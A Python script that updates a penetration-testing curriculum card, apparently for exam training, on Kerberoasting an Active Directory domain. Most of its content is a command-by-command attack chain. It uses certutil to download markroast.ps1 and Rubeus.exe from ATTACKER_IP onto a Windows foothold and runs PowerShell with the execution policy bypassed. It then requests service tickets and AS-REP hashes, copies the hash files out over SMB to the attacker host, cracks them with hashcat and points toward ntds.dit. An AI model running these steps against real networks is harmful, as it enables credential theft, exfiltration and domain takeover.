#!/usr/bin/env python3
"""Align v4-ad-markroast with house conventions: plain http.server + SMB
exfil (drop markserve), ATTACKER_IP token, env:'kali' on every Kali line so
they get the RUN ON KALI badge like the other cards."""
import json
from pathlib import Path

PRIMARIES = [
    {
        "cmd": "cd ~/evil && python3 -m http.server 8081",
        "explanation": "Serve ~/evil over HTTP. markroast.ps1 and Rubeus.exe are already staged there. Leave this running in its own terminal.",
        "env": "kali"
    },
    {
        "cmd": "cmd /c \"certutil -urlcache -f http://ATTACKER_IP:8081/markroast.ps1 %TEMP%\\markroast.ps1 && certutil -urlcache -f http://ATTACKER_IP:8081/Rubeus.exe %TEMP%\\Rubeus.exe\"",
        "explanation": "On your Windows foothold: pull both files into %TEMP%. markroast auto-discovers Rubeus.exe when it sits in the same folder, so no -RubeusPath flag needed.",
        "env": "windows"
    },
    {
        "cmd": "powershell -ep bypass -f $env:TEMP\\markroast.ps1 -Scope stats",
        "explanation": "Recon only: lists every Kerberoastable account with encryption type and PwdLastSet, no TGS requested, nothing logged as a ticket request. Decides whether the full roast is worth it.",
        "env": "windows"
    },
    {
        "cmd": "powershell -ep bypass -f $env:TEMP\\markroast.ps1 -Auto -Scope all -HashFile $env:TEMP\\markroast_hashes",
        "explanation": "The real roast: requests every SPN account's TGS and writes markroast_hashes.m13100.txt (RC4) and .m19700.txt (AES256) into %TEMP%, one file per hashcat mode so a cracking run never mixes modes.",
        "env": "windows"
    }
]

ALTERNATIVES = [
    {
        "cmd": "impacket-smbserver s ~/evil -smb2support -username k -password k",
        "explanation": "Exfil share: start a quick SMB server over ~/evil so the Windows box can copy the hash files straight back to Kali. Leave it running.",
        "env": "kali"
    },
    {
        "cmd": "cmd /c \"net use \\\\ATTACKER_IP\\s /user:k k && copy %TEMP%\\markroast_hashes.m13100.txt \\\\ATTACKER_IP\\s\\ && copy %TEMP%\\markroast_hashes.m19700.txt \\\\ATTACKER_IP\\s\\\"",
        "explanation": "On the box: mount the share and copy both hash files back - they land in ~/evil on Kali. Skip the m19700 copy if the roast produced no AES hashes.",
        "env": "windows"
    },
    {
        "cmd": "hashcat -m 13100 ~/evil/markroast_hashes.m13100.txt /usr/share/wordlists/rockyou.txt",
        "explanation": "Crack the RC4 TGS hashes first - orders of magnitude faster than AES. Plain rockyou gets most exam service accounts.",
        "env": "kali"
    },
    {
        "cmd": "hashcat -m 19700 ~/evil/markroast_hashes.m19700.txt /usr/share/wordlists/rockyou.txt",
        "explanation": "AES256 TGS, if any came back. Slower but the same wordlist still cracks weak service passwords. Use -m 19600 for AES128.",
        "env": "kali"
    },
    {
        "cmd": "hashcat -m 13100 ~/evil/markroast_hashes.m13100.txt /usr/share/wordlists/rockyou.txt -r /usr/share/john/rules/best64.rule",
        "explanation": "Rockyou exhausted on RC4? Rerun with best64 for the obvious mutations (Password1!, Summer2024). OneRuleToRuleThemAll is the heavier follow-up - background it and move on.",
        "env": "kali"
    },
    {
        "cmd": "powershell -ep bypass -f $env:TEMP\\markroast.ps1 -Auto -Scope asrep -HashFile $env:TEMP\\markroast_hashes",
        "explanation": "AS-REP sibling - accounts with DontRequirePreauth, no valid creds needed at all. Writes markroast_hashes.m18200.txt; copy it back the same way and crack with -m 18200.",
        "env": "windows"
    },
    {
        "cmd": "hashcat -m 18200 ~/evil/markroast_hashes.m18200.txt /usr/share/wordlists/rockyou.txt",
        "explanation": "Crack the AS-REP hashes. Note 13100 vs 18200 - same `$krb5...$23$` prefix but different hashcat modes; markroast tracks the real mode per account so the files are never mixed.",
        "env": "kali"
    },
    {
        "cmd": "",
        "explanation": "Every crack: add the service account to Loot as a domain password cred, set it Active, then re-run spray and BloodHound - the SPN name hints at the next move (MSSQLSvc -> SQL on that host, http/web* -> IIS app-pool, *backup* -> Backup Operators / ntds.dit).",
        "step": True
    }
]


def main():
    path = Path("curriculum.json")
    data = json.load(path.open())
    for x in data:
        if x["id"] == "v4-ad-markroast":
            x["commands"] = PRIMARIES
            x["alternatives"] = ALTERNATIVES
            x["description"] = "Already on a domain-joined Windows box with any valid domain cred? This is the faster route: serve ~/evil over HTTP, pull markroast.ps1 + Rubeus.exe to the box, roast on-host, then SMB the hash files back to Kali to crack. No local admin needed."
            with path.open("w") as f:
                json.dump(data, f, indent=1, ensure_ascii=False)
                f.write("\n")
            print(f"Updated {x['id']}: {len(PRIMARIES)} primaries, {len(ALTERNATIVES)} alternatives")
            return 0
    print("ERROR: v4-ad-markroast not found")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
